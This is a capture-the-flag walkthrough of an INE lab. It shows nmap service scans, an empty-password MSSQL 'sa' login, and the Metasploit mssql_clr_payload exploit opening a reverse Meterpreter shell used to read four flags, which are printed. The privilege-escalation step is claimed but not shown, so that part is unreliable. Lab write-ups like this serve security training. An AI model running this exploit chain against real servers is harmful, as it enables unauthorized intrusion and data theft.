# Host & Network Penetration Testing: The Metasploit Framework CTF 1

Windows systems are common targets in penetration testing due to their extensive use in corporate environments. This lab focuses on exploiting Windows-based services and configurations using the Metasploit Framework (MSF). Participants will gain hands-on experience accessing vulnerable services, exploring sensitive directories, and escalating privileges to retrieve hidden information.

The objective is to highlight the risks associated with misconfigured accounts, exposed directories, and improper privilege management in Windows environments.

## Lab Environment

In this lab environment, you will have GUI access to a Kali machine. The target machine will be accessible at target.ine.local.

Objective: Use Metasploit and manual investigation techniques to capture the following flags:

- Flag 1: Gain access to the MSSQLSERVER account on the target machine to retrieve the first flag.
- Flag 2: Locate the second flag within the Windows configuration folder.
- Flag 3: The third flag is also hidden within the system directory. Find it to uncover a hint for accessing the final flag.
- Flag 4: Investigate the Administrator directory to find the fourth flag.

## Tools

The best tools for this lab are:

- Nmap
- Metasploit Framework
- mssql

## POC

![alt text](image.png)

## Solutions

### Flag 1: Gain access to the MSSQLSERVER account on the target machine to retrieve the first flag.

First, as usual we do network scanning to get the services running on the target machine:

```sh
┌──(root㉿INE)-[~]
└─# nmap -Pn -sV -O -T4 target.ine.local -oN target_services.txt
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-10-16 18:21 IST
Stats: 0:00:40 elapsed; 0 hosts completed (1 up), 1 undergoing Service Scan
Service scan Timing: About 40.00% done; ETC: 18:23 (0:00:59 remaining)
Stats: 0:01:16 elapsed; 0 hosts completed (1 up), 1 undergoing Script Scan
NSE Timing: About 0.00% done
Nmap scan report for target.ine.local (10.0.31.245)
Host is up (0.0029s latency).
Not shown: 990 closed tcp ports (reset)
PORT      STATE SERVICE            VERSION
135/tcp   open  msrpc              Microsoft Windows RPC
139/tcp   open  netbios-ssn        Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds       Microsoft Windows Server 2008 R2 - 2012 microsoft-ds
1433/tcp  open  ms-sql-s           Microsoft SQL Server 2012 11.00.6020; SP3
3389/tcp  open  ssl/ms-wbt-server?
49152/tcp open  msrpc              Microsoft Windows RPC
49153/tcp open  msrpc              Microsoft Windows RPC
49154/tcp open  msrpc              Microsoft Windows RPC
49155/tcp open  msrpc              Microsoft Windows RPC
49176/tcp open  msrpc              Microsoft Windows RPC
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.94SVN%E=4%D=10/16%OT=135%CT=1%CU=34021%PV=Y%DS=3%DC=I%G=Y%TM=6A
OS:D21E20%P=x86_64-pc-linux-gnu)SEQ(SP=101%GCD=1%ISR=10F%TI=I%CI=I%II=I%SS=
OS:S%TS=7)OPS(O1=M546NW8ST11%O2=M546NW8ST11%O3=M546NW8NNT11%O4=M546NW8ST11%
OS:O5=M546NW8ST11%O6=M546ST11)WIN(W1=2000%W2=2000%W3=2000%W4=2000%W5=2000%W
OS:6=2000)ECN(R=Y%DF=Y%T=7F%W=2000%O=M546NW8NNS%CC=Y%Q=)T1(R=Y%DF=Y%T=7F%S=
OS:O%A=S+%F=AS%RD=0%Q=)T2(R=Y%DF=Y%T=7F%W=0%S=Z%A=S%F=AR%O=%RD=0%Q=)T3(R=Y%
OS:DF=Y%T=7F%W=0%S=Z%A=O%F=AR%O=%RD=0%Q=)T4(R=Y%DF=Y%T=7F%W=0%S=A%A=O%F=R%O
OS:=%RD=0%Q=)T5(R=Y%DF=Y%T=7F%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)T6(R=Y%DF=Y%T=7F
OS:%W=0%S=A%A=O%F=R%O=%RD=0%Q=)T7(R=Y%DF=Y%T=7F%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q
OS:=)U1(R=Y%DF=N%T=7F%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=Y
OS:%DFI=N%T=7F%CD=Z)

Network Distance: 3 hops
Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 76.05 seconds
```

we know that sql server is running on port 1443. now we need to determine the exact version of mssql using NSE:

```sh
┌──(root㉿INE)-[~]
└─# nmap -Pn -sV -p1433 --script=ms-sql-info target.ine.local      
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-10-16 18:29 IST
Nmap scan report for target.ine.local (10.0.31.245)
Host is up (0.0032s latency).

PORT     STATE SERVICE  VERSION
1433/tcp open  ms-sql-s Microsoft SQL Server 2012 11.00.6020.00; SP3
| ms-sql-info: 
|   10.0.31.245\MSSQLSERVER: 
|     Instance name: MSSQLSERVER
|     Version: 
|       name: Microsoft SQL Server 2012 SP3
|       number: 11.00.6020.00
|       Product: Microsoft SQL Server 2012
|       Service pack level: SP3
|       Post-SP patches applied: false
|     TCP port: 1433
|_    Clustered: false

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 6.26 seconds
```

now we use NSE to determine whether we could login to mssql service without password:

```sh
┌──(root㉿INE)-[~]
└─# nmap -Pn -sV -p1433 --script=ms-sql-empty-password target.ine.local          
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-10-16 18:27 IST
Nmap scan report for target.ine.local (10.0.31.245)
Host is up (0.0032s latency).

PORT     STATE SERVICE  VERSION
1433/tcp open  ms-sql-s Microsoft SQL Server 2012
| ms-sql-empty-password: 
|   10.0.31.245\MSSQLSERVER: 
|_    sa:<empty> => Login Success

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 6.26 seconds
```

yes, we can and the username is just the default `sa` without us having to specify the password.

next, we do exploitation to gain meterpreter access to the server:

```sh
msf6 > use exploit/windows/mssql/mssql_clr_payload
[*] No payload configured, defaulting to windows/meterpreter/reverse_tcp
msf6 exploit(windows/mssql/mssql_clr_payload) > info

       Name: Microsoft SQL Server Clr Stored Procedure Payload Execution
     Module: exploit/windows/mssql/mssql_clr_payload
   Platform: Windows
       Arch: x86, x64
 Privileged: No
    License: Metasploit Framework License (BSD)
       Rank: Excellent
  Disclosed: 1999-01-01

Provided by:
  Lee Christensen
  Nathan Kirk
  OJ Reeves

Available targets:
      Id  Name
      --  ----
  =>  0   Automatic

Check supported:
  Yes

Basic options:
  Name               Current Setting  Required  Description
  ----               ---------------  --------  -----------
  DATABASE           master           yes       The database to load the CLR As
                                                sembly into.
  PASSWORD                            no        The password for the specified
                                                username
  RHOSTS                              yes       The target host(s), see https:/
                                                /docs.metasploit.com/docs/using
                                                -metasploit/basics/using-metasp
                                                loit.html
  RPORT              1433             yes       The target port (TCP)
  USERNAME           sa               no        The username to authenticate as
  USE_WINDOWS_AUTHE  false            yes       Use windows authentication (req
  NT                                            uires DOMAIN option set)

Payload information:

Description:
  This module executes an arbitrary native payload on a Microsoft SQL
  server by loading a custom SQL CLR Assembly into the target SQL
  installation, and calling it directly with a base64-encoded payload.

  The module requires working credentials in order to connect directly to the
  MSSQL Server.

  This method requires the user to have sufficient privileges to install a custom
  SQL CRL DLL, and invoke the custom stored procedure that comes with it.

  This exploit does not leave any binaries on disk.

  Tested on MS SQL Server versions: 2005, 2012, 2016 (all x64).

References:
  http://sekirkity.com/command-execution-in-sql-server-via-fileless-clr-based-custom-stored-procedure/


View the full module info with the info -d command.
```

notice that the above exploit is able to be run on mssql version 2012. now we continue the exploitation process:

```sh
msf6 exploit(windows/mssql/mssql_clr_payload) > setg RHOSTS target.ine.local
RHOSTS => target.ine.local
msf6 exploit(windows/mssql/mssql_clr_payload) > show options

Module options (exploit/windows/mssql/mssql_clr_payload):

   Name               Current Setting   Required  Description
   ----               ---------------   --------  -----------
   DATABASE           master            yes       The database to load the CLR
                                                  Assembly into.
   PASSWORD                             no        The password for the specifie
                                                  d username
   RHOSTS             target.ine.local  yes       The target host(s), see https
                                                  ://docs.metasploit.com/docs/u
                                                  sing-metasploit/basics/using-
                                                  metasploit.html
   RPORT              1433              yes       The target port (TCP)
   USERNAME           sa                no        The username to authenticate
                                                  as
   USE_WINDOWS_AUTHE  false             yes       Use windows authentication (r
   NT                                             equires DOMAIN option set)


Payload options (windows/meterpreter/reverse_tcp):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   EXITFUNC  process          yes       Exit technique (Accepted: '', seh, thre
                                        ad, process, none)
   LHOST     10.10.43.2       yes       The listen address (an interface may be
                                         specified)
   LPORT     4444             yes       The listen port


Exploit target:

   Id  Name
   --  ----
   0   Automatic



View the full module info with the info, or info -d command.

msf6 exploit(windows/mssql/mssql_clr_payload) > set payload windows/x64/meterpreter/reverse_tcp
payload => windows/x64/meterpreter/reverse_tcp
msf6 exploit(windows/mssql/mssql_clr_payload) > exploit

[*] Started reverse TCP handler on 10.10.43.2:4444 
[!] 10.0.31.245:1433 - Setting EXITFUNC to 'thread' so we don't kill SQL Server
[*] 10.0.31.245:1433 - Database does not have TRUSTWORTHY setting on, enabling ...
[*] 10.0.31.245:1433 - Database does not have CLR support enabled, enabling ...
[*] 10.0.31.245:1433 - Using version v3.5 of the Payload Assembly
[*] 10.0.31.245:1433 - Adding custom payload assembly ...
[*] 10.0.31.245:1433 - Exposing payload execution stored procedure ...
[*] 10.0.31.245:1433 - Executing the payload ...
[*] 10.0.31.245:1433 - Removing stored procedure ...
[*] 10.0.31.245:1433 - Removing assembly ...
[*] Sending stage (201798 bytes) to 10.0.31.245
[*] 10.0.31.245:1433 - Restoring CLR setting ...
[*] 10.0.31.245:1433 - Restoring Trustworthy setting ...
[*] Meterpreter session 1 opened (10.10.43.2:4444 -> 10.0.31.245:49503) at 2026-10-16 18:54:00 +0530

meterpreter >
```

now that we gained the meterpreter access, the first flag is in C:\flag1.txt

```sh
meterpreter > cat c:/flag1.txt
23be859f4b4145aebbeba7728e5b03d4
```

### Flag 2: Locate the second flag within the Windows configuration folder.

the second flag is in `c:/Windows/System32/config`

```sh
meterpreter > cd c:/Windows/System32/config
[-] stdapi_fs_chdir: Operation failed: Access is denied.
```

see when we try to access the folder, access is denied. We have to do privilege escalation:

```sh
meterpreter > cd c:/Windows/System32/config
meterpreter > cat flag2.txt 
fb8fce15bba649f8a15fdf5849b76f8c
```

### Flag 3: The third flag is also hidden within the system directory. Find it to uncover a hint for accessing the final flag.

the third flag is in `c:/Windows/System32` so we have to list all the available files with regex:

```sh
meterpreter > cd ..
meterpreter > shell
Process 1748 created.
Channel 4 created.
Microsoft Windows [Version 6.3.9600]
(c) 2013 Microsoft Corporation. All rights reserved.

c:\Windows\System32>dir *.txt /s
dir *.txt /s
 Volume in drive C has no label.
 Volume Serial Number is 5CD6-020B

 Directory of c:\Windows\System32\catroot2

01/04/2022  03:38 AM           129,815 dberr.txt
               1 File(s)        129,815 bytes

 Directory of c:\Windows\System32\config

10/16/2026  12:49 PM                34 flag2.txt
               1 File(s)             34 bytes

 Directory of c:\Windows\System32\config\systemprofile\AppData\Local\Amazon\Ec2Config\Logs

08/13/2015  04:06 PM               579 FrameworkLaunchException.txt
               1 File(s)            579 bytes

 Directory of c:\Windows\System32\drivers

06/18/2013  02:41 PM               646 gmreadme.txt
               1 File(s)            646 bytes

 Directory of c:\Windows\System32\drivers\etc

10/16/2026  12:49 PM                34 EscaltePrivilageToGetThisFlag.txt
               1 File(s)             34 bytes
```

okay we get the third flag which is in `c:\Windows\System32\drivers\etc\EscaltePrivilageToGetThisFlag.txt`:

```sh
c:\Windows\System32\drivers\etc>^C
Terminate channel 4? [y/N]  y
meterpreter > pwd
c:\Windows\System32
meterpreter > cd drivers/etcc
[-] stdapi_fs_chdir: Operation failed: The system cannot find the file specified.
meterpreter > cd drivers/etc
meterpreter > ls
Listing: c:\Windows\System32\drivers\etc
========================================

Mode            Size   Type  Last modified             Name
----            ----   ----  -------------             ----
100666/rw-rw-r  34     fil   2026-10-16 18:19:23 +053  EscaltePrivilageToGetThi
w-                           0                         sFlag.txt
100666/rw-rw-r  824    fil   2013-08-22 18:55:41 +053  hosts
w-                           0
100666/rw-rw-r  3683   fil   2013-08-22 21:08:13 +053  lmhosts.sam
w-                           0
100666/rw-rw-r  407    fil   2013-08-22 18:55:41 +053  networks
w-                           0
100666/rw-rw-r  1358   fil   2013-08-22 18:55:41 +053  protocol
w-                           0
100666/rw-rw-r  17463  fil   2013-08-22 18:55:41 +053  services
w-                           0

meterpreter > cat EscaltePrivilageToGetThisFlag.txt 
c5a33b7745d84fef9d6698947e2f83c4
```

### Flag 4: Investigate the Administrator directory to find the fourth flag.

we go to the administrator dir:

```sh
meterpreter > pwd
c:\Users\Administrator
meterpreter > cd c:/Users/Administrator
meterpreter > cd Desktop\\
meterpreter > ls
Listing: c:\Users\Administrator\Desktop
=======================================

Mode              Size  Type  Last modified              Name
----              ----  ----  -------------              ----
100666/rw-rw-rw-  282   fil   2025-01-09 12:42:42 +0530  desktop.ini
100666/rw-rw-rw-  34    fil   2026-10-16 18:19:23 +0530  flag4.txt

meterpreter > cat flag4.txt 
b214413005ac42a797b4722fd478dfce
```
